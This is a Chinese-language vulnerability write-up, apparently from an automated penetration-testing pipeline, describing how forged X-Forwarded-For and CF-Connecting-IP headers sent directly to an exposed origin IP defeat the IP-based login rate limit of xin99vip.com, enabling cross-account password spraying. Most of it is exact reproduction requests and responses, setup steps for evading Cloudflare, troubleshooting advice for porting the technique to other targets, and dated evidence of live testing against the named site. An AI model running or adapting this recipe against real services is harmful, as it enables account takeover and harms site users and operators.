# xin99vip /internal/player/v1/auth/login —— IP 级登录失败限速桶键取伪造头（X-Forwarded-For / CF-Connecting-IP），跨账号口令喷洒绕过

## 原理
登录接口的「全用户名累计失败」限速桶按**客户端 IP** 计数，而服务端取的"客户端 IP"来自请求头 X-Forwarded-For / CF-Connecting-IP（直连源站时这两个头完全由请求方控制）。任意伪造即可切换到全新限速桶，单一出口可持续喷洒不同用户名而不触发 429。
**影响边界**：按用户名的 5 次失败锁独立于 IP 且仍生效 → 单账号无法无限爆破，影响限定为跨账号口令喷洒（password spray）。

## 前置条件
1. 能直连源站 IP 107.149.105.189:80，Host: xin99vip.com（源站暴露与直连验证见同工厂 waf 条目 xin99vip-origin-ip-cf-bypass-no-ratelimit）。必须绑物理网卡并禁用本机系统代理（unset HTTP(S)_PROXY / curl --noproxy '*'），否则流量回到 CF 边缘，伪造头会被覆盖、看到的是 CF 层限速。
2. 先饱和本机出口的「全用户名失败桶」：同一出口连续约 20 次失败登录，制造 429 基线（否则对照不显著）。

## 复现请求与判据
① 基线——本机桶饱和后正常请求被 429：
```
POST /internal/player/v1/auth/login HTTP/1.1
Host: xin99vip.com
Content-Type: application/json

{"username":"nouser1691r","password":"WrongPass1!"}
```
→ HTTP/1.1 429 {"code":1001,"message":"尝试过多，请稍后再试"}

② 伪造 X-Forwarded-For → 切换到全新限速桶，IP 级 429 被绕过：
```
POST /internal/player/v1/auth/login HTTP/1.1
Host: xin99vip.com
X-Forwarded-For: 203.0.113.77
Content-Type: application/json

{"username":"nouser1691r","password":"WrongPass1!"}
```
→ HTTP/1.1 400 {"code":1001,"message":"账户或密码不正确~"}

③ 按用户名的 5 次失败锁仍生效且与 IP 无关（限定影响范围）：
```
POST /internal/player/v1/auth/login HTTP/1.1
Host: xin99vip.com
X-Forwarded-For: 198.51.100.10
Content-Type: application/json

{"username":"probe1691a","password":"WrongPass1!"}
```
→ HTTP/1.1 429（probe1691a 为已锁用户名，带任意伪造头仍 429）

补充头对照：CF-Connecting-IP: 203.0.113.79 同样绕过（HTTP 400）；带 X-Real-IP 不影响（仍 429，即真实 IP 桶未变）；True-Client-IP 不认（仍 429）。

## 判定成立的判据
同一出口、同一全新用户名、同一假口令：不带伪造头 → 429「尝试过多」；带伪造 X-Forwarded-For / CF-Connecting-IP → 400「账户或密码不正确~」。且已锁用户名带伪造头仍 429，证明用户名锁键独立于 IP。

## 失败时的常见原因
- 请求走了系统代理 / 回到 CF 边缘：伪造头被覆盖，看到的 429 是 CF 层限速——必须 --noproxy '*' 直连源站 IP。
- 出口桶未饱和：没有 429 基线时对照不显著，先打满约 20 次失败登录。
- 网关对 XFF 的覆盖/追加策略差异：本接口按请求头整值作桶键；移植到其它目标时先确认网关是覆盖还是追加 XFF（取首值还是末值）。
- 期望"单账号无限爆破"会失败：per-username 5 次锁与 IP 无关，本漏洞只放大跨账号喷洒。

## 实测证据
2026-11-03 Mac-mini（en1 192.168.2.101）curl 直连源站 107.149.105.189，未使用任何代理；原始结果记录于任务工作目录 i1691/spray_main.txt 与本轮命令回显。
- 同一出口、全新用户名 nouser1691r：带 X-Forwarded-For: 203.0.113.77 → HTTP 400（未被限速）；不带 XFF / 带 X-Real-IP → HTTP 429（本机真实 IP 桶已饱和）；带 CF-Connecting-IP: 203.0.113.79 → HTTP 400（同样绕过）；带 True-Client-IP → HTTP 429（不认该头）。
- 已锁用户 probe1691a 带 XFF 仍 429，证明用户名锁独立于 IP。